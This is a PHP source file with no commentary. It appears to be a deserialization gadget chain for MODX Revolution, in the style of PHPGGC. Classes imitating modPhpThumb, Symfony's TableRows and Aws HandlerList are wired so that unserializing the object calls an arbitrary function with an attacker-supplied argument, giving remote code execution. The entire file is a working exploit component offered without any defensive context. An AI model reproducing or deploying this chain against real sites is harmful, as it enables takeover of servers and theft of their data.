<?php

namespace MODX\Revolution
{
    class modPhpThumb
    {
        public $tempFilesToDelete;

        public function __construct($function, $parameter)
        {
            $this->tempFilesToDelete = new \Symfony\Component\Console\Helper\TableRows($function, $parameter);
        }
    }
}

namespace Symfony\Component\Console\Helper
{
    class TableRows
    {
        private $generator;

        public function __construct($function, $parameter)
        {
            $this->generator = [new \Aws\HandlerList($function, $parameter), 'resolve'];
        }
    }
}

namespace Aws
{
    class HandlerList
    {
        private $handler;
        private $sorted;

        public function __construct($function, $parameter)
        {
            $this->handler = [$parameter];
            $this->sorted = ['current', $function];
        }
    }
}
